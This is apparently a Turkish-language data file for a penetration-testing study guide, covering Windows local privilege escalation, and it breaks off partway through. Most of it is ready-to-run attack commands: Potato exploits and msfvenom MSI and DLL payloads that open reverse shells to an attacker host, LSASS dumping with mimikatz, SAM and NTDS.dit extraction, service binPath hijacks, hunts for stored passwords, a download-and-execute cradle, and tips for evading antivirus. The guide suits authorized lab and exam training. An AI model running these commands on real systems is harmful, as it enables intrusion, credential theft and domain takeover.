/* Section 9 — Windows Local PrivEsc (host içi SYSTEM'e yükselme) */
window.GW.push({
  id: "privesc",
  num: 9,
  navTitle: "Windows Local PrivEsc",
  title: "Windows Local PrivEsc (Host İçi)",
  stage: "privesc",
  intro:
    "<p>Bir Windows host'ta <b>düşük yetkili shell</b> aldın (web shell, servis hesabı, evil-winrm user). " +
    "Amaç: aynı makinede <strong>NT AUTHORITY\\SYSTEM</strong> veya lokal admin olmak. AD'de bu genelde " +
    "domain'e giden kapıdır — SYSTEM olunca [[dumping]] ile SAM/LSASS/NTDS boşaltır, cached ticket/hash " +
    "toplarsın.</p>" +
    "<p><b>İlk refleks — <code>whoami /priv</code> çıktısını OKU.</b> Bir tek satır çoğu zaman tüm işi bitirir:</p>" +
    "<ul>" +
    "<li><code>SeImpersonatePrivilege</code> <b>Enabled</b> → <b>Potato ailesi</b> = neredeyse garanti SYSTEM (servis/web hesapları bunu taşır).</li>" +
    "<li><code>SeBackupPrivilege</code> / <code>SeRestorePrivilege</code> → SAM+SYSTEM ya da NTDS.dit'i disk üzerinden kopyala.</li>" +
    "<li><code>SeDebugPrivilege</code> → LSASS dump.</li>" +
    "<li><code>SeTakeOwnership</code> / <code>SeLoadDriver</code> / <code>SeManageVolume</code> → dolaylı ama sağlam yollar.</li>" +
    "</ul>" +
    "<p>Privilege yoksa sıra <b>yanlış yapılandırmalara</b> gelir: AlwaysInstallElevated, unquoted service path, " +
    "zayıf servis izinleri, DLL hijack, kayıtlı cred'ler. Aşağıdaki tablo <code>whoami /priv</code> satırını doğrudan tekniğe bağlar. " +
    "Elle avlanmadan önce <b>otomasyon</b> (winPEAS / PowerUp / Seatbelt) çalıştır; ama çıktıyı okumayı bil.</p>",
  callouts: [
    { kind: "tip", text: "**Önce yetkiyi kontrol et:** `whoami /priv` + `whoami /groups` + `whoami /all`. `SeImpersonate` veya `SeAssignPrimaryToken` **Enabled** görürsen doğrudan [[#se-impersonate]] Potato — makinede başka bir şeye bakma bile. Bu iki privilege IIS/MSSQL/servis hesaplarının varsayılanıdır." },
    { kind: "warn", text: "**Windows sürümü Potato seçimini belirler.** JuicyPotato (BITS CLSID) **Server 2019 / Win10 1809+** üstünde kapatıldı. Modern hedefte `PrintSpoofer` / `GodPotato` / `RoguePotato` kullan. `systeminfo` veya `[System.Environment]::OSVersion` ile build'i öğren, aşağıdaki seçim tablosuna bak." },
    { kind: "tip", text: "**AV takılırsa** binary'leri diskten çalıştırmak yerine in-memory yükle, adını değiştir, ya da `.NET` reflection (`Seatbelt`/`SharpUp` `execute-assembly`) kullan. winPEAS'in `.bat` sürümü çoğu zaman `.exe`'den daha az yakalanır." }
  ],
  tables: [
    {
      title: "whoami /priv → hangi tekniğe giderim",
      headers: ["Privilege", "Ne verir", "Teknik"],
      rows: [
        ["<span class='port-open'>SeImpersonatePrivilege</span>", "Token taklidi → **SYSTEM** (Potato)", "[[#se-impersonate]]"],
        ["<span class='port-open'>SeAssignPrimaryTokenPrivilege</span>", "Primary token ata → SYSTEM (Potato)", "[[#se-impersonate]]"],
        ["<span class='port-open'>SeBackupPrivilege</span>", "Her dosyayı **oku** (SAM/SYSTEM/NTDS)", "[[#se-backup]]"],
        ["<span class='port-open'>SeRestorePrivilege</span>", "Her dosyayı/registry'yi **yaz**", "[[#se-backup]]"],
        ["<span class='port-open'>SeDebugPrivilege</span>", "Process'e bağlan → LSASS dump", "[[#se-debug]]"],
        ["<span class='port-open'>SeTakeOwnershipPrivilege</span>", "Sahiplen → SYSTEM dosyasını ele geçir", "[[#se-misc]]"],
        ["<span class='port-open'>SeLoadDriverPrivilege</span>", "Zafiyetli sürücü yükle → kernel", "[[#se-misc]]"],
        ["<span class='port-open'>SeManageVolumePrivilege</span>", "C:\\ tam yazma → DLL hijack", "[[#se-misc]]"]
      ]
    },
    {
      title: "Hangi Windows → Hangi Potato",
      headers: ["Hedef sürüm", "Çalışan Potato", "Not"],
      rows: [
        ["Win 7 / 8 / Server 2008–2016, Win10 <1809", "**JuicyPotato** (`-t * -c {CLSID}`)", "BITS/DCOM CLSID hâlâ açık"],
        ["Server 2016 / 2019, Win10", "**PrintSpoofer** (`-i -c cmd`)", "Spooler → named pipe; en temiz seçim"],
        ["Server 2019 / 2022, Win10 1809+ / Win11", "**GodPotato** (`-cmd \"cmd /c whoami\"`)", "DCOM OXID, en geniş uyumluluk"],
        ["Win10 1809+ / Server 2019 (JP kapalı)", "**RoguePotato** (`-r <ip> -l 9999`)", "OXID resolver relay; portu aç"],
        ["ADCS/EFS açık host", "**SharpEfsPotato** / **JuicyPotatoNG**", "EFSRPC / yeni DCOM CLSID"]
      ]
    }
  ],
  techniques: [
    {
      id: "se-impersonate",
      title: "SeImpersonate / SeAssignPrimaryToken → Potato Ailesi",
      term: "Potato (token impersonation)",
      when: "🎯 `whoami /priv` çıktısında **SeImpersonatePrivilege** veya **SeAssignPrimaryTokenPrivilege** = **Enabled**. IIS `iis apppool\\...`, `NT SERVICE\\MSSQLSERVER`, `LOCAL SERVICE`, `NETWORK SERVICE` hesabındaysan bu neredeyse kesin vardır. Bu bölümdeki EN kritik teknik.",
      prereq: "Host içinde çalışan bir shell (web/servis/winrm). Yüklenebilir bir binary (yazma+çalıştırma izni olan bir dizin, ör. `C:\\Windows\\Temp`, `C:\\Users\\Public`). Windows build'ini bil (Potato seçimi için).",
      commands: [
        { label: "PrintSpoofer", code: "# Server 2016/2019 + Win10 — Spooler named-pipe. En temiz.\n# doğrudan interaktif SYSTEM shell:\nPrintSpoofer.exe -i -c cmd\n# ya da reverse shell tetikle (nc dinleyicin $LHOST:4444):\nPrintSpoofer.exe -c \"C:\\Windows\\Temp\\nc.exe $LHOST 4444 -e cmd\"" },
        { label: "GodPotato", code: "# 2019/2022 + Win11 dahil en geniş uyum (DCOM OXID)\n# .NET sürümüne göre ikilisini seç: GodPotato-NET4.exe / -NET35\nGodPotato-NET4.exe -cmd \"cmd /c whoami\"\n# reverse shell:\nGodPotato-NET4.exe -cmd \"C:\\Windows\\Temp\\nc.exe -e cmd $LHOST 4444\"" },
        { label: "JuicyPotato", code: "# ESKİ hedef (2016 ve altı, Win10 <1809). BITS CLSID hâlâ açık.\nJuicyPotato.exe -l 1337 -p C:\\Windows\\System32\\cmd.exe -a \"/c C:\\Windows\\Temp\\nc.exe $LHOST 4444 -e cmd\" -t * -c {4991d34b-80a1-4291-83b6-3328366b9097}\n# -t * ikisini de dener (CreateProcessWithToken + AsUser)\n# CLSID çalışmazsa OS'a uygun CLSID listesinden başka biri dene (ohpe.it/juicy-potato)" },
        { label: "JuicyPotatoNG", code: "# JP'nin yeniden canlandırılmışı — yeni DCOM CLSID/port ile 2019/2022'de çalışabilir\nJuicyPotatoNG.exe -t * -p \"C:\\Windows\\System32\\cmd.exe\" -a \"/c whoami\"" },
        { label: "RoguePotato", code: "# JP kapalıysa (1809+). OXID resolver relay — 135'i dışarı yönlendir.\n# Kali'de socat relay (redirector) çalıştır:\n#   socat tcp-listen:135,reuseaddr,fork tcp:$LHOST:9999\n# Hedefte:\nRoguePotato.exe -r $LHOST -e \"C:\\Windows\\Temp\\nc.exe $LHOST 4444 -e cmd\" -l 9999" },
        { label: "SharpEfsPotato", code: "# EFSRPC üzerinden — Spooler kapalı olsa bile çalışır\nSharpEfsPotato.exe -p C:\\Windows\\System32\\cmd.exe -a \"/c whoami > C:\\Windows\\Temp\\out.txt\"\ntype C:\\Windows\\Temp\\out.txt" }
      ],
      output: "📤 Komut çıktısında/shell'de `whoami` = **nt authority\\system**. Reverse shell varyantında dinleyicine SYSTEM shell düşer. Başarı işareti: yeni process SYSTEM token taşır.",
      next: "🔗 SYSTEM oldun → [[dumping]] ile SAM+SYSTEM (`reg save`/secretsdump) ve LSASS'i boşalt; cached domain cred / makine hesabı hash'i topla → [[domainpriv]] ve [[fullchain]].",
      stuck: "❌ PrintSpoofer `Named pipe` hatası → Spooler kapalı, GodPotato/RoguePotato dene. JuicyPotato `COM ... failed` → OS'a uygun **CLSID** değiştir ya da JP zaten kapalı (1809+), RoguePotato'ya geç. RoguePotato bağlanmıyor → 135 relay (socat) portunu ve `-r` IP'sini kontrol et. `.NET` hatası → GodPotato-NET35 sürümünü dene.",
      boxes: ["Jeeves", "Jacko", "Kevin", "Nickel", "Querier", "Bounty", "Remote"],
      deeper: "HackTricks → Roguepotato & Friends · ired.team → Token Impersonation"
    },
    {
      id: "se-backup",
      title: "SeBackupPrivilege / SeRestorePrivilege → Hive & NTDS Çekme",
      term: "SeBackup/SeRestore file read",
      when: "🎯 `whoami /priv` içinde **SeBackupPrivilege** (ve/veya SeRestore) Enabled. Genelde \"Backup Operators\" grubu üyesiysen. SYSTEM olmadan bile **her dosyayı okuma** yetkisi verir — SAM/SYSTEM hive'ları veya DC'de NTDS.dit.",
      prereq: "SeBackupPrivilege Enabled (Backup Operators). Yazma için hedef bir dizin. DC'deyse NTDS.dit yolu `C:\\Windows\\NTDS\\ntds.dit` (kilitli — shadow copy gerekir).",
      commands: [
        { label: "Windows", code: "# lokal makinede SAM+SYSTEM hive'larını backup semantiğiyle kopyala\nreg save hklm\\sam C:\\Windows\\Temp\\sam.hive\nreg save hklm\\system C:\\Windows\\Temp\\system.hive\n# (SECURITY de cached logon için faydalı)\nreg save hklm\\security C:\\Windows\\Temp\\security.hive" },
        { label: "PowerShell", code: "# kilitli dosyayı SeBackup ile kopyalamak için robocopy /b (backup mode)\nrobocopy /b C:\\Windows\\NTDS C:\\Windows\\Temp\\ntds ntds.dit\n# veya diskshadow gölge kopyası (aşağıda)" },
        { label: "diskshadow", code: "# DC'de kilitli ntds.dit için Volume Shadow Copy (script dosyası yaz):\n# --- dosya: C:\\Windows\\Temp\\ds.txt ---\n# set context persistent nowriters\n# add volume c: alias raj\n# create\n# expose %raj% z:\n# ---------------------------------------\ndiskshadow /s C:\\Windows\\Temp\\ds.txt\n# gölge sürücü z:'den ntds.dit + SYSTEM'i backup-mode kopyala\nrobocopy /b z:\\Windows\\NTDS C:\\Windows\\Temp\\ntds ntds.dit\nreg save hklm\\system C:\\Windows\\Temp\\system.hive" },
        { label: "Linux", code: "# hive'ları Kali'ye çek (smbserver/evil-winrm download), sonra:\n# lokal SAM'den lokal admin NTLM:\nsecretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL\n# DC ise NTDS.dit'ten tüm domain hash'leri:\nsecretsdump.py -ntds ntds.dit -system system.hive LOCAL" }
      ],
      output: "📤 `secretsdump` çıktısında `Administrator:500:aad3b...:<nthash>:::` (lokal) veya NTDS'ten `krbtgt`, domain kullanıcı NTLM'leri. Lokal admin hash'i → Pass-the-Hash.",
      next: "🔗 Çıkarılan hash ile [[dumping]] (PtH `nxc smb $IP -u Administrator -H $HASH`), krbtgt aldıysan [[domainpriv]] Golden Ticket, tam zincir [[fullchain]].",
      stuck: "❌ `reg save Access denied` → SeBackup Enabled değil (`whoami /priv`); winrm'de privilege devre dışıysa `SeBackupPrivilege` token'ını etkinleştiren `SeBackupPrivilegeCmdLets`/`Set-SeBackupPrivilege` kullan. ntds.dit `sharing violation` → dosya kilitli, mutlaka diskshadow/robocopy /b. secretsdump `LOCAL` boş → SYSTEM hive'ı eksik, üçünü de al.",
      boxes: ["Access", "Blackfield", "Timelapse", "Return", "Fuse"],
      deeper: "HackTricks → SeBackupPrivilege · ired.team → NTDS dumping"
    },
    {
      id: "se-debug",
      title: "SeDebugPrivilege → LSASS Dump",
      term: "SeDebug / LSASS",
      when: "🎯 `whoami /priv` içinde **SeDebugPrivilege** Enabled (admin token'larında sık, bazı servis hesaplarında da). Process belleğine bağlanıp LSASS'ten cleartext/hash/ticket çekmek istiyorsun.",
      prereq: "SeDebugPrivilege Enabled. procdump.exe ya da mimikatz binary'si (veya comsvcs.dll — yerleşik).",
      commands: [
        { label: "Windows", code: "# yerleşik comsvcs.dll ile LSASS minidump (ekstra binary gerekmez)\ntasklist /fi \"imagename eq lsass.exe\"        # PID'i al\nrundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump <LSASS_PID> C:\\Windows\\Temp\\lsass.dmp full" },
        { label: "procdump", code: "# Sysinternals procdump (imzalı, sık AV-bypass)\nprocdump.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\lsass.dmp" },
        { label: "mimikatz", code: "# canlı (host içinde)\nmimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\"\n# ya da dump'ı Kali'de pypykatz ile parse et:\n# pypykatz lsa minidump lsass.dmp" }
      ],
      output: "📤 `.dmp` dosyası + parse çıktısında oturum açmış kullanıcıların NTLM hash'i, Kerberos ticket'ları, bazen cleartext parola. Domain admin oturumu açıksa jackpot.",
      next: "🔗 Bulunan cred/hash/ticket → [[dumping]] ve [[kerberos]] (Pass-the-Ticket). Domain hesabı bulduysan [[domainpriv]].",
      stuck: "❌ LSASS okunamıyor → **PPL (RunAsPPL)** aktif olabilir; mimikatz `!+` `!processprotect` ya da mimidrv sürücüsü gerekir. AV LSASS erişimini engelliyorsa comsvcs MiniDump veya remote (nanodump) dene. `privilege::debug ERROR` → SeDebug yok, admin değilsin.",
      boxes: ["Blackfield", "Sizzle", "Monteverde", "Resolute"],
      deeper: "HackTricks → Dumping LSASS · ired.team → LSASS memory"
    },
    {
      id: "se-misc",
      title: "SeTakeOwnership / SeLoadDriver / SeManageVolume (Kısa Kartlar)",
      term: "diğer privilege abuse'ları",
      when: "🎯 `whoami /priv` içinde bu daha nadir privilege'lardan biri Enabled ve SeImpersonate/SeBackup yok. Her biri farklı bir yoldan yükseltir.",
      prereq: "İlgili privilege Enabled. SeLoadDriver için zafiyetli/imzalı sürücü (Capcom.sys vb.). SeManageVolume için exploit binary.",
      commands: [
        { label: "SeTakeOwnership", code: "# hedef SYSTEM dosyasını/servis binary'sini sahiplen, sonra izin ver ve değiştir\ntakeown /f \"C:\\Program Files\\Vuln\\service.exe\"\nicacls \"C:\\Program Files\\Vuln\\service.exe\" /grant $USER:F\n# artık dosyayı payload ile değiştir → servis restart'ta SYSTEM çalışır\ncopy /y C:\\Windows\\Temp\\rev.exe \"C:\\Program Files\\Vuln\\service.exe\"\n# klasik hedef: utilman.exe / sethc.exe sahiplenip cmd ile değiştir" },
        { label: "SeManageVolume", code: "# SeManageVolumeExploit → C:\\ üzerinde tam yazma → C:\\Windows'a DLL koy (DLL hijack)\nSeManageVolumeExploit.exe\n# sonra yükseltilmiş bir binary'nin aradığı bir DLL'i (ör. tzres.dll) C:\\Windows\\System32'ye yerleştir\n# ör: systeminfo.exe -> tzres.dll hijack" },
        { label: "SeLoadDriver", code: "# zafiyetli imzalı sürücü yükle (Capcom.sys) → kernel exec\n# EoPLoadDriver.exe ile HKCU altında servis anahtarı yazıp NtLoadDriver çağır:\nEoPLoadDriver.exe System\\CurrentControlSet\\MyDrv C:\\Windows\\Temp\\Capcom.sys\n# sonra Capcom exploit (ExploitCapcom.exe) ile SYSTEM shell" }
      ],
      output: "📤 SeTakeOwnership: değiştirdiğin binary/servis SYSTEM olarak payload'ı çalıştırır. SeManageVolume: C:\\ yazma → hijack DLL SYSTEM context'te yüklenir. SeLoadDriver: kernel exploit → SYSTEM.",
      next: "🔗 Elde ettiğin SYSTEM/admin ile [[dumping]] → [[fullchain]]. Sağlam yol yoksa [[#automation]] ile ek yanlış-yapılandırma ara.",
      stuck: "❌ SeLoadDriver çoğu modern hedefte **DSE (Driver Signature Enforcement)** yüzünden zordur — sınavda öncelik verme, önce Potato/servis yollarını tüket. SeTakeOwnership'te dosyayı değiştirdikten sonra servisin gerçekten SYSTEM çalıştığından emin ol (`sc qc <svc>` → `SERVICE_START_NAME: LocalSystem`).",
      boxes: ["Fuse", "Kotarak", "Static"],
      deeper: "HackTricks → Abusing Tokens · decoder.cloud → SeManageVolume"
    },
    {
      id: "always-install-elevated",
      title: "AlwaysInstallElevated → SYSTEM MSI",
      term: "AlwaysInstallElevated",
      when: "🎯 winPEAS/manuel taramada HKLM **ve** HKCU'da `AlwaysInstallElevated = 0x1` görürsün. İki anahtar da 1 olmalı. Ayarlıysa herhangi bir .msi'yi SYSTEM olarak kurabilirsin.",
      prereq: "Her iki registry değeri de = 1. `msiexec` erişimi.",
      commands: [
        { label: "Windows", code: "# iki anahtarı da doğrula — İKİSİ de 0x1 olmalı\nreg query HKLM\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated\nreg query HKCU\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated" },
        { label: "Linux", code: "# Kali'de SYSTEM reverse-shell MSI üret\nmsfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f msi -o evil.msi\n# (x86 hedefte: -p windows/shell_reverse_tcp -f msi)" },
        { label: "Windows", code: "# hedefte sessiz kur → SYSTEM olarak çalışır (nc -lvnp 443 dinle)\nmsiexec /quiet /qn /i C:\\Windows\\Temp\\evil.msi" },
        { label: "PowerShell", code: "# PowerUp ile tek satır (kontrol + exploit)\nImport-Module .\\PowerUp.ps1\nGet-UnattendedInstallFile; Write-UserAddMSI   # test MSI üretir" }
      ],
      output: "📤 `nc` dinleyicine **SYSTEM** shell düşer. `Write-UserAddMSI` çalıştırıldığında yeni lokal admin oluşturma penceresi/etkisi.",
      next: "🔗 SYSTEM → [[dumping]] → [[fullchain]].",
      stuck: "❌ Sadece HKCU 1, HKLM 0 (veya tersi) → çalışmaz, iki anahtar da gerekli. `msiexec` bir şey yapmıyorsa MSI mimarisi (x86/x64) hedefle uyuşmuyor olabilir; diğerini üret. AV MSI'yi siliyorsa `Write-UserAddMSI` gibi zararsız payload dene.",
      boxes: ["Gofer", "Love", "Nickel"],
      deeper: "HackTricks → AlwaysInstallElevated · PowerUp → Get-RegistryAlwaysInstallElevated"
    },
    {
      id: "unquoted-service-path",
      title: "Unquoted Service Path",
      term: "unquoted service path",
      when: "🎯 `wmic service` çıktısında **tırnaksız** ve **boşluk içeren** bir binary path görürsün (ör. `C:\\Program Files\\Some App\\svc.exe`). Windows path'i boşluklarda böler → araya kendi exe'ni koyabilirsin.",
      prereq: "Boşluklu+tırnaksız path'teki ara dizinlerden birine **yazma** izni. Servisi başlatma/durdurma izni ya da yeniden başlatma (reboot / auto-start).",
      commands: [
        { label: "Windows", code: "# tüm servisleri path ile listele, tırnaksız + boşluklu olanları süz\nwmic service get name,displayname,pathname,startmode | findstr /i \"auto\" | findstr /i /v \"c:\\windows\\\\\" | findstr /i /v \"\\\"\"\n# tek servisi incele\nsc qc <ServiceName>" },
        { label: "PowerShell", code: "# ara dizine yazma iznin var mı? (icacls ile W/M/F ara)\nicacls \"C:\\Program Files\\Some App\"\n# PowerUp otomatik bulur + exploit eder:\nImport-Module .\\PowerUp.ps1\nGet-ServiceUnquoted -Verbose" },
        { label: "Windows", code: "# path: C:\\Program Files\\Some App\\svc.exe  → Windows önce şunu dener:\n#   C:\\Program.exe , sonra  C:\\Program Files\\Some.exe\n# yazabildiğin ilk boşluğa payload koy:\ncopy C:\\Windows\\Temp\\rev.exe \"C:\\Program Files\\Some.exe\"\n# servisi tetikle (izin varsa)\nsc stop <ServiceName> & sc start <ServiceName>" }
      ],
      output: "📤 Servis (genelde LocalSystem) başlarken senin `Some.exe`'ni çalıştırır → dinleyicine SYSTEM shell.",
      next: "🔗 SYSTEM → [[dumping]] → [[fullchain]]. Servis başlatamıyorsan reboot bekle veya [[#weak-service-perms]]'e bak.",
      stuck: "❌ Ara dizine yazamıyorsan bu vektör ölü — `icacls` ile gerçekten `(W)`/`(M)`/`(F)` olduğunu doğrula. Servis `LocalSystem` değil düşük hesap çalışıyorsa (`sc qc` → SERVICE_START_NAME) kazanç sınırlı. `sc start Access denied` → servisi durdurup başlatamıyorsan reboot/auto-start'a güven.",
      boxes: ["Servmon", "Slort", "Jacko", "Chatterbox"],
      deeper: "HackTricks → Unquoted Service Path · PayloadsAllTheThings"
    },
    {
      id: "weak-service-perms",
      title: "Zayıf Servis İzinleri (binPath Hijack)",
      term: "weak service ACL",
      when: "🎯 `accesschk` bir servis üzerinde kullanıcına `SERVICE_CHANGE_CONFIG` / `SERVICE_ALL_ACCESS` (WRITE) verdiğini gösterir. Servisin **binPath**'ini doğrudan değiştirip SYSTEM komut çalıştırabilirsin.",
      prereq: "Servis config'ini değiştirme izni (accesschk `SERVICE_CHANGE_CONFIG`). Servisi durdurup başlatma izni veya reboot.",
      commands: [
        { label: "accesschk", code: "# kullanıcının yazabileceği servisleri bul (Sysinternals)\naccesschk.exe /accepteula -uwcqv $USER *\n# ya da geniş: herkesin yazabildikleri\naccesschk.exe /accepteula -uwcqv \"Everyone\" *\naccesschk.exe /accepteula -uwcqv \"Authenticated Users\" *\n# belirli servisi doğrula\naccesschk.exe /accepteula -uwcqv <ServiceName>" },
        { label: "Windows", code: "# binPath'i payload'a çevir (LocalSystem çalışıyorsa SYSTEM elde edilir)\nsc config <ServiceName> binPath= \"C:\\Windows\\Temp\\rev.exe\"\n# NOT: binPath= ile = arasında boşluk YOK, sonrasında boşluk VAR (sc sözdizimi)\n# hesabı da LocalSystem yapmak istersen:\nsc config <ServiceName> obj= \"LocalSystem\" password= \"\"\n# tetikle\nnet stop <ServiceName> & net start <ServiceName>" },
        { label: "PowerShell", code: "# PowerUp tek satırda config edilebilir servisi bulur + abuse eder\nImport-Module .\\PowerUp.ps1\nGet-ModifiableService -Verbose\nInvoke-ServiceAbuse -Name <ServiceName> -Command \"net localgroup administrators $USER /add\"" }
      ],
      output: "📤 Servis start olunca binPath komutu SYSTEM çalışır → reverse shell veya `net localgroup administrators` ile eklenen admin (`net localgroup administrators` ile doğrula).",
      next: "🔗 SYSTEM/admin → [[dumping]] → [[fullchain]].",
      stuck: "❌ `sc config` sözdizimi hassas: `binPath= ` (eşittelden sonra boşluk) olmazsa sessizce hata. Servis durdurulamıyorsa `net start` reboot'a kadar beklet ya da `Invoke-ServiceAbuse` kullan. accesschk `no matching` → yazma izni yok, başka vektör.",
      boxes: ["Algernon", "Kevin", "Steel Mountain", "Optimum"],
      deeper: "HackTricks → Windows Services · PowerUp → Invoke-ServiceAbuse"
    },
    {
      id: "misconfig-hijack",
      title: "DLL Hijack / Scheduled Task / Autorun (Kısa Kartlar)",
      term: "writable path hijack",
      when: "🎯 Servis yolları temiz ama yazılabilir bir DLL arama yolu, senin değiştirebildiğin bir zamanlanmış görev script'i, ya da AutoRun binary'si var. Ayrıcalıklı bir process senin dosyanı yükleyene kadar bekle.",
      prereq: "Ayrıcalıklı process/görevin aradığı bir yola (DLL dizini, task script'i, Startup klasörü, AutoRun binary) **yazma** izni.",
      commands: [
        { label: "DLL Hijack", code: "# eksik/yazılabilir DLL ara (Procmon 'NAME NOT FOUND' + yazılabilir dizin)\n# PowerUp:\nFind-PathDLLHijack\n# payload DLL üret (DllMain'de komut) ve arama yoluna koy:\nmsfvenom -p windows/x64/exec CMD=\"C:\\Windows\\Temp\\rev.exe\" -f dll -o hijack.dll" },
        { label: "Scheduled Task", code: "# görevleri ve çalıştıkları binary'yi listele\nschtasks /query /fo LIST /v | findstr /i \"TaskName Run As User Task To Run\"\n# yazabildiğin bir script/exe'yi görev SYSTEM çalıştırıyorsa değiştir\nicacls \"C:\\Scripts\\backup.bat\"\necho C:\\Windows\\Temp\\rev.exe >> C:\\Scripts\\backup.bat" },
        { label: "Autorun", code: "# AutoRun / Startup girdileri (PowerUp + registry)\nGet-ModifiableRegistryAutoRun\nreg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n# yazılabilir Startup klasörüne payload koy (kullanıcı/admin logon'da tetiklenir)\ncopy C:\\Windows\\Temp\\rev.exe \"C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\rev.exe\"" }
      ],
      output: "📤 Ayrıcalıklı process/görev tetiklendiğinde payload o context'te (çoğu zaman SYSTEM ya da admin logon) çalışır → shell.",
      next: "🔗 Tetiklenip shell aldığında [[dumping]] → [[fullchain]]. Zamanlama gerektirir; sınavda sabırla dinleyici aç.",
      stuck: "❌ DLL hijack'te doğru **mimari** (x86/x64) ve doğru DLL adı şart; Procmon'la tam yükleme yolunu doğrula. Scheduled task görevi ne zaman koştuğunu bilmiyorsan `/v` çıktısındaki `Next Run Time`'a bak. Startup sadece o kullanıcı login olunca çalışır — admin login'i garanti değil.",
      boxes: ["Bastard", "Nickel", "DVR4", "Craft"],
      deeper: "HackTricks → DLL Hijacking · PowerUp → Find-PathDLLHijack"
    },
    {
      id: "saved-creds",
      title: "Kayıtlı Kimlik Bilgileri (cmdkey, runas, dosyalar, history)",
      term: "stored credentials",
      when: "🎯 Privilege/servis yolu yok. Diskte, registry'de veya credential store'da **saklı parola** ararsın. `cmdkey /list` admin cred gösterebilir; unattend.xml / web.config / PowerShell history sık jackpot.",
      prereq: "Host içinde okuma erişimi. runas için `cmdkey`'de kayıtlı bir hedef cred.",
      commands: [
        { label: "Windows", code: "# kayıtlı credential'lar (runas /savecred için)\ncmdkey /list\n# varsa o cred ile komut çalıştır (parola görmeden):\nrunas /savecred /user:CORP\\Administrator \"C:\\Windows\\Temp\\rev.exe\"" },
        { label: "Windows", code: "# Winlogon otomatik-logon parolası (cleartext olabilir)\nreg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v DefaultPassword\nreg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v DefaultUserName" },
        { label: "Windows", code: "# unattend / sysprep / config dosyalarında parola\ntype C:\\Windows\\Panther\\Unattend.xml\ntype C:\\Windows\\Panther\\Unattend\\Unattended.xml\ntype C:\\Windows\\System32\\Sysprep\\sysprep.xml\n# geniş grep: parola geçen tüm dosyalar\nfindstr /si password *.xml *.ini *.txt *.config 2>nul\nfindstr /si /m \"passw\" C:\\*.config C:\\inetpub\\*.config 2>nul" },
        { label: "PowerShell", code: "# PowerShell komut geçmişi (parola sık burada!)\ntype %APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt\nGet-Content (Get-PSReadlineOption).HistorySavePath\n# saklı PSCredential / DPAPI, IIS web.config app pool cred:\nC:\\Windows\\System32\\inetsrv\\appcmd.exe list apppool /text:* | findstr /i password" }
      ],
      output: "📤 Cleartext parola (`DefaultPassword`, unattend `<Password>`, history satırı) veya `cmdkey`'de admin girdisi → `runas /savecred` ile o hesabın shell'i.",
      next: "🔗 Bulunan cred/host-admin parola → PtH/PtT değil doğrudan login; domain hesabıysa [[dumping]], [[domainpriv]], [[fullchain]]. Aynı parola başka hostta da olabilir (password reuse → [[pivoting]]).",
      stuck: "❌ unattend.xml `<Password>` base64 olabilir → decode et (`plaintext=false` ise base64+'AdministratorPassword' suffix'i çıkar). `cmdkey` cred var ama `runas /savecred` sessiz → hedef binary yolunu/tetiği kontrol et, GUI olmayan session'da reverse shell payload ver.",
      boxes: ["Jerry", "Fuse", "Nest", "Bankrobber", "Chatterbox"],
      deeper: "HackTricks → Windows Local Privesc → Credentials · Sp4c3Tr4v3l3r/OSCP"
    },
    {
      id: "automation",
      title: "Otomasyon: winPEAS / PowerUp / Seatbelt / SharpUp",
      term: "privesc enum otomasyonu",
      when: "🎯 Host'a düştüğün ilk an — elle avlanmadan önce toplu tarama. Bu araçlar tüm bu bölümdeki vektörleri (privilege, servis, unquoted, AlwaysInstallElevated, cred) tek seferde bulur. ÇIKTIYI OKU: kırmızı = yüksek olasılık.",
      prereq: "Host içinde shell + araç binary'sini indirebilme (smbserver/certutil/evil-winrm upload).",
      commands: [
        { label: "winPEAS", code: "# en kapsamlı. exe sürümü + renkli çıktı; .bat AV'ye daha görünmez\nwinPEASx64.exe\nwinPEASany.exe quiet cmd fast   # daha hızlı, daha az gürültü\nwinPEAS.bat                     # binary bloklanırsa" },
        { label: "PowerUp", code: "# PowerShell — tek komutta tüm servis/registry/dll kontrolleri\npowershell -ep bypass\nImport-Module .\\PowerUp.ps1\nInvoke-AllChecks\n# indirmeden bellekten:\n# IEX(New-Object Net.WebClient).DownloadString('http://$LHOST/PowerUp.ps1'); Invoke-AllChecks" },
        { label: "Seatbelt", code: "# .NET — sistem güvenlik durumu, cred, autorun, patch seviyesi\nSeatbelt.exe -group=all\nSeatbelt.exe -group=user     # sadece kullanıcı odaklı (hızlı)" },
        { label: "SharpUp", code: "# PowerUp'ın C# portu (execute-assembly ile in-memory güzel gider)\nSharpUp.exe audit" },
        { label: "Windows", code: "# yerleşik hızlı bakış — araç yokken bile ilk refleks:\nwhoami /all\nwhoami /priv\nwhoami /groups\nsysteminfo   # OS build + hotfix → kernel exploit (WES-NG) için" }
      ],
      output: "📤 winPEAS: kırmızı/sarı vurgulu bulgular (SeImpersonate, modifiable service, AlwaysInstallElevated, cleartext cred). PowerUp: `[+] ...` satırları + hazır `AbuseFunction`. Seatbelt: cred/autorun envanteri. `systeminfo` → eksik hotfix (kernel exploit).",
      next: "🔗 Bulguya göre yukarıdaki ilgili tekniğe dal: SeImpersonate → [[#se-impersonate]]; modifiable service → [[#weak-service-perms]]; AlwaysInstallElevated → [[#always-install-elevated]]; cred → [[#saved-creds]]. Kernel exploit adayı → `systeminfo`'yu Kali'de `windows-exploit-suggester` / WES-NG ile eşle.",
      stuck: "❌ winPEAS.exe AV siliyorsa `.bat` sürümü ya da PowerUp/Seatbelt kullan. `Import-Module` execution policy hatası → `powershell -ep bypass` veya `-nop`. Çok gürültü → `winPEASany quiet cmd fast` veya Seatbelt `-group=user` ile daralt. Hiçbir şey çıkmıyorsa `systeminfo` + WES-NG ile kernel exploit'e bak (son çare).",
      boxes: ["Optimum", "Kotarak", "MedJed", "Shenzi"],
